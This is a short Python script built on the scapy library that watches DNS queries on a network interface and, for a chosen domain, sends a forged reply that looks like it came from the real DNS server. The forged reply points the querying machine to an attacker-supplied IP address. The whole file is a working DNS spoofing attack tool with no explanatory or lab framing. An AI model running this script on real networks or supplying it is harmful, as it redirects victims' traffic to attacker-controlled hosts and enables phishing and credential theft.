from scapy.all import sniff, sendp, Ether, IP, UDP, DNS, DNSRR, get_if_hwaddr
import sys
targetDomain = sys.argv[1]
spoofIP      = sys.argv[2]
interface    = sys.argv[3]

def handle(packet):
    # only DNS queries
    if not packet.haslayer(DNS) or packet[DNS].qr != 0:
        return
    qname = packet[DNS].qd.qname.decode().rstrip('.')
    if qname != targetDomain:
        return

    # copy the fields out of the real query
    txid    = packet[DNS].id
    srcport = packet[UDP].sport
    victimIP     = packet[IP].src
    vMAC    = packet[Ether].src
    serverIP     = packet[IP].dst

    # build the forged reply
    forged = (
        Ether(src=get_if_hwaddr(interface), dst=vMAC) /   
        IP(src=serverIP, dst=victimIP) /                            # to look like it came from the DNS server
        UDP(sport=53, dport=srcport) /                    
        DNS(
            id=txid,                
            qr=1, aa=1,              
            qd=packet[DNS].qd,       # echo the original question section
            an=DNSRR(rrname=qname, rdata=spoofIP, ttl=300) 
        )
    )
    print("Forged DNS reply sent")
    sendp(forged, iface=interface, verbose=0)

sniff(iface=interface, filter="udp port 53", prn=handle, store=0)